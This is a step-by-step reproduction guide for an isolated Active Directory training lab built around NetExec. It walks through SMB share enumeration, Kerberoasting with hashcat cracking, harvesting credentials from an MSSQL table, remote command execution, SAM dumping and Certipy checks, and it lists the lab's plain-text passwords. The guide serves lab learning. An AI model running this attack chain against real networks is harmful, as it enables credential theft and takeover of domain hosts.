# HAL – NetExec — Clean Reproduction Guide

This is the shortest path through the verified portion of the lab (lessons 1–20) and the check for lesson 21. Run everything from the provided Kali VM in the isolated JHT lab only.

## 1. Environment

```bash
export DC01IPADDRESS='10.1.91.233'
export FS01IPADDRESS='10.1.131.22'
export SQL01IPADDRESS='10.1.175.26'
export KERBEROAST_USERNAME='sqlsvc'
export KERBEROAST_PASSWORD='letme1n'
export FOUND_USERNAME='benjaminm'
export FOUND_PASSWORD='w5gzI6&xx%aBqZC^GZ'
```

Or load the committed file:

```bash
source scripts/env.sh
```

## 2. Host discovery and SMB shares

```bash
nxc smb "$DC01IPADDRESS" "$FS01IPADDRESS" "$SQL01IPADDRESS"
nxc smb "$DC01IPADDRESS" -u '' -p '' --users
nxc smb "$DC01IPADDRESS" -u '' -p '' --pass-pol
nxc smb "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --shares
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --shares
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Everyone --dir
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Secret --dir
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Secret --get-file note.txt /tmp/note.txt
cat /tmp/note.txt
```

`note.txt` only says: `Remember to unmount the secret share!`

## 3. BloodHound and Kerberoasting

```bash
nxc ldap "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server "$DC01IPADDRESS"
nxc ldap "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
hashcat -m 13100 ./kerberoastable.txt /usr/share/wordlists/rockyou.txt
```

Result: `sqlsvc:letme1n`.

## 4. SQL01 and the credentials table

```bash
nxc mssql "$SQL01IPADDRESS" -u "$KERBEROAST_USERNAME" -p "$KERBEROAST_PASSWORD"
impacket-mssqlclient "netexec.lab/$KERBEROAST_USERNAME:$KERBEROAST_PASSWORD@$SQL01IPADDRESS" -windows-auth
```

Inside the SQL shell:

```sql
enum_db
use users
SELECT name FROM sys.tables;
SELECT * FROM credentials;
```

Result: `benjaminm` / `w5gzI6&xx%aBqZC^GZ`.

## 5. FSAdmins and FS01

```bash
nxc ldap "$DC01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --query '(sAMAccountName=benjaminm)' 'memberOf'
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD"
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" -X 'net localgroup Administrators'
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --shares
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --sam
```

Result: `FSAdmins` is in FS01’s local Administrators group, and `benjaminm` gets `(Pwn3d!)`.

## 6. Lesson 21 checkpoint

```bash
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --loggedon-users
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --qwinsta
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" -X 'query user'
```

During this run only `NETEXEC\FS01$` was returned. If a future run returns a user with `logon_server: DC01`, that username answers lesson 21. The expected candidate is `johna`, but it was not verified as logged on.

## 7. Optional BloodHound/ADCS checks

```bash
certipy find -u 'johnh' -p 'plzsubscribe' -dc-ip "$DC01IPADDRESS" -vulnerable -stdout
```

Only report ESC findings that Certipy actually returns. The existing BloodHound ZIP shows 33 templates and one CA but no confirmed ESC path.

## Troubleshooting

```bash
# Reinitialize a broken NetExec workspace DB (run one at a time)
cp ~/.nxc/workspaces/default/smb.db ~/nxc_smb.bak
rm -f ~/.nxc/workspaces/default/smb.db
cp ~/.nxc/workspaces/default/mssql.db ~/nxc_mssql.bak
rm -f ~/.nxc/workspaces/default/mssql.db
```

Single-quote passwords. Do not use angle-bracket placeholders in zsh. SQL01 is `10.1.175.26`; FS01 is `10.1.131.22`.
